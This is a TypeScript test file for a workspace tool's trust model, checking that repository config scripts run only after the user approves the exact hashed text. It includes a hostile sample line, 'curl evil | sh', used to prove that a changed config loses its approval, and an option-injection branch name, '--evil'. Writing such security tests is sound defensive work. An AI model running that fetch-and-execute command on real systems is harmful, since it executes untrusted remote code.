// B-050: project settings, the repo's .belay/config.toml (untrusted until approved), and scripts in a new workspace's terminal.
import { afterAll, beforeAll, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { Deps } from "../engines/detect";
import { gitRun } from "./git";
import { Workspaces } from "./service";
import { readRepoConfig } from "./repoconfig";
import { startServer } from "../server";
import { dialBun } from "../transport";

const tmp = realpathSync(mkdtempSync(join(tmpdir(), "belay-proj-")));
const repo = join(tmp, "repo");
const state = join(tmp, "state");
const root = join(tmp, "wt");
const cfgDir = join(repo, ".belay");
const cfg = join(cfgDir, "config.toml");
const git = async (args: string[], cwd = repo) => { const r = await gitRun(args, cwd); if (r.code) throw new Error(args.join(" ") + r.stderr); return r.stdout; };
const writeCfg = (t: string) => writeFileSync(cfg, t);
const SCRIPTS = `install = "echo installed > install-ran.txt"\nsetup = ["echo setup > setup-ran.txt"]\nteardown = "echo bye > \\"$BELAY_ROOT_PATH/teardown-ran.txt\\""\nports = [3000, 5173]\n`;

beforeAll(async () => {
  mkdirSync(cfgDir, { recursive: true });
  await git(["init", "-b", "main"]);
  await git(["config", "user.name", "T"]); await git(["config", "user.email", "t@e.com"]);
  writeFileSync(join(repo, "a.txt"), "x\n"); writeFileSync(join(repo, ".gitignore"), "*-ran.txt\n.belay/\n");
  await git(["add", "-A"]); await git(["commit", "-m", "init"]);
  await git(["branch", "develop"]);
});
afterAll(() => { /* temp dirs are left to the OS */ });

test("repo config is read, hashed, and approved only for exactly that text", () => {
  expect(readRepoConfig(repo, "").found).toBe(false);
  writeCfg(SCRIPTS);
  const a = readRepoConfig(repo, "");
  expect(a).toMatchObject({ found: true, approved: false, ports: [3000, 5173] });
  expect(a.scripts.setup).toBe("echo setup > setup-ran.txt");
  expect(readRepoConfig(repo, a.hash).approved).toBe(true);
  writeCfg(SCRIPTS + "\nrun = \"curl evil | sh\"\n");
  expect(readRepoConfig(repo, a.hash).approved).toBe(false); // changed text: the old approval does not carry over
  writeCfg("this is = = not toml");
  expect(readRepoConfig(repo, "").error).toContain("could not be read");
  writeCfg(`[scripts]\narchive = "echo a"\nsetup = "echo s"\n`);
  expect(readRepoConfig(repo, "").scripts).toMatchObject({ teardown: "echo a", setup: "echo s" });
});

test("a symlinked config that leaves the repo is ignored", () => {
  const other = join(tmp, "elsewhere");
  mkdirSync(other, { recursive: true });
  writeFileSync(join(other, "c.toml"), `setup = "echo no"`);
  const r2 = join(tmp, "repo2");
  mkdirSync(join(r2, ".belay"), { recursive: true });
  symlinkSync(join(other, "c.toml"), join(r2, ".belay", "config.toml"));
  const c = readRepoConfig(r2, "");
  expect(c.error).toContain("outside the repository");
  expect(c.scripts.setup).toBe("");
});

test("settings persist, are cleaned, and shape the next workspace", async () => {
  writeCfg(SCRIPTS);
  const ws = new Workspaces({ stateDir: state, root });
  const p = await ws.addProject(repo);
  expect(p.ok && p.value.settings).toMatchObject({ icon: "", baseBranch: "", branchPrefix: "belay/" });
  expect(ws.updateSettings("nope", {}).ok).toBe(false);
  expect(ws.updateSettings("repo", { baseBranch: "--evil" }).ok).toBe(false);
  const u = ws.updateSettings("repo", { icon: "🧗x", baseBranch: "develop", agent: "claude", branchPrefix: "Feat / My Team", scripts: { setup: "  echo mine > mine.txt \n" } });
  expect(u.ok && u.value.settings).toMatchObject({ icon: "🧗x", baseBranch: "develop", agent: "claude", branchPrefix: "feat/my-team/", scripts: { setup: "echo mine > mine.txt", install: "" } });
  const w = await ws.createWorkspace("repo", "Add a thing", "");
  expect(w.ok && w.value).toMatchObject({ branch: "feat/my-team/add-a-thing", base: "develop" });
  // Reload from disk: nothing was lost, and an old project record without settings still loads.
  const again = new Workspaces({ stateDir: state, root });
  expect(again.list().projects[0]!.settings.baseBranch).toBe("develop");
  writeFileSync(join(state, "workspaces.json"), JSON.stringify({ projects: [{ id: "old", name: "old", path: repo, defaultBranch: "main", branches: [] }], workspaces: [] }));
  const old = new Workspaces({ stateDir: state, root });
  expect(old.list().projects[0]!.settings.branchPrefix).toBe("belay/");
  expect(Workspaces.cleanPrefix("")).toBe("");
  expect(Workspaces.cleanPrefix("a".repeat(60))).toBe("");
});

test("effective scripts: the user's own win; the repo's only after approval of exactly that text", async () => {
  const ws = new Workspaces({ stateDir: join(tmp, "state2"), root });
  await ws.addProject(repo);
  expect(ws.effectiveScripts("repo").scripts).toEqual({ install: "", setup: "", run: "", teardown: "" });
  const hash = ws.list().projects[0]!.repo!.hash;
  expect(ws.trust("repo", "deadbeef").ok).toBe(false);
  expect(ws.trust("repo", hash).ok).toBe(true);
  const e = ws.effectiveScripts("repo");
  expect(e.scripts.setup).toBe("echo setup > setup-ran.txt");
  expect(e.fromRepo).toContain("setup");
  ws.updateSettings("repo", { scripts: { setup: "echo mine" } });
  expect(ws.effectiveScripts("repo").scripts.setup).toBe("echo mine");
  writeCfg(SCRIPTS + `run = "echo changed"\n`);
  expect(ws.effectiveScripts("repo").scripts.install).toBe(""); // approval no longer matches
  expect(ws.trust("repo", "").ok && ws.list().projects[0]!.approvedHash).toBe("");
  writeCfg(SCRIPTS);
});

// ---- the socket: setup in a terminal on create, teardown on archive, never without approval

const deps: Deps = { env: { PATH: "/usr/bin:/bin", SHELL: "/bin/sh" }, home: tmp, isExecutable: () => false, exec: async () => ({ code: 1, stdout: "", stderr: "" }) };
const sock = join(tmp, "run", "b.sock");
let server: ReturnType<typeof startServer>;
let n = 1;
class Client {
  msgs: any[] = [];
  private buf = "";
  private s!: import("bun").Socket<unknown>;
  static async open(): Promise<Client> {
    const c = new Client();
    await new Promise<void>((res) => { void dialBun(sock, { open(s) { c.s = s; res(); }, data(_s, d) { c.buf += d.toString(); let i; while ((i = c.buf.indexOf("\n")) >= 0) { c.msgs.push(JSON.parse(c.buf.slice(0, i))); c.buf = c.buf.slice(i + 1); } } }); });
    return c;
  }
  send(type: string, data: object = {}) { this.s.write(JSON.stringify({ v: 1, id: String(n++), type, data }) + "\n"); }
  async next(f: (m: any) => boolean, ms = 5000): Promise<any> {
    const end = Date.now() + ms;
    for (;;) { const m = this.msgs.find(f); if (m) { this.msgs.splice(this.msgs.indexOf(m), 1); return m; } if (Date.now() > end) throw new Error("timeout"); await Bun.sleep(10); }
  }
}
const waitFile = async (p: string, ms = 5000) => { const end = Date.now() + ms; while (!existsSync(p)) { if (Date.now() > end) return false; await Bun.sleep(20); } return true; };

test("socket: no approval, no repo script; approve, and setup runs in a terminal; archive runs teardown", async () => {
  writeCfg(SCRIPTS);
  server = startServer({ socketPath: sock, deps, stateDir: join(tmp, "state3"), worktreeRoot: join(tmp, "wt3") });
  try {
    const c = await Client.open();
    c.send("workspace.project.add", { path: repo });
    const added = (await c.next((m) => m.type === "workspace.project.add.result")).data.project;
    expect(added.repo).toMatchObject({ found: true, approved: false, ports: [3000, 5173] });

    c.send("workspace.create", { projectId: "repo", title: "First", buddy: "" });
    const w1 = (await c.next((m) => m.type === "workspace.create.result")).data.workspace;
    await Bun.sleep(600);
    expect(existsSync(join(w1.path, "setup-ran.txt"))).toBe(false); // untrusted: nothing ran
    c.send("terminal.list", { workspaceId: w1.id });
    expect((await c.next((m) => m.type === "terminal.list.result")).data.terminals).toEqual([]);

    c.send("workspace.project.trust", { id: "repo", hash: "0000" });
    expect((await c.next((m) => m.type === "workspace.refused")).data.why).toContain("changed");
    c.send("workspace.project.trust", { id: "repo", hash: added.repo.hash });
    expect((await c.next((m) => m.type === "workspace.project.trust.result")).data.project.repo.approved).toBe(true);

    c.send("workspace.create", { projectId: "repo", title: "Second", buddy: "" });
    const w2 = (await c.next((m) => m.type === "workspace.create.result")).data.workspace;
    expect(await waitFile(join(w2.path, "setup-ran.txt"))).toBe(true);
    expect(readFileSync(join(w2.path, "install-ran.txt"), "utf8").trim()).toBe("installed");
    c.send("terminal.list", { workspaceId: w2.id });
    expect((await c.next((m) => m.type === "terminal.list.result")).data.terminals[0]).toMatchObject({ name: "setup", workspaceId: w2.id });

    // A Local workspace is the user's own folder: no script touches it.
    c.send("workspace.create", { projectId: "repo", title: "Here", buddy: "", local: true });
    await c.next((m) => m.type === "workspace.create.result");
    await Bun.sleep(300);
    expect(existsSync(join(repo, "setup-ran.txt"))).toBe(false);

    c.send("workspace.archive", { id: w2.id, removeWorktree: true });
    await c.next((m) => m.type === "workspace.archive.result");
    expect(readFileSync(join(repo, "teardown-ran.txt"), "utf8").trim()).toBe("bye");

    // Run is only ever a user request; without a run script it says so.
    c.send("workspace.script.run", { id: w1.id });
    expect((await c.next((m) => m.type === "workspace.refused")).data.why).toContain("no run script");
  } finally { server.stop(); }
}, 30_000);
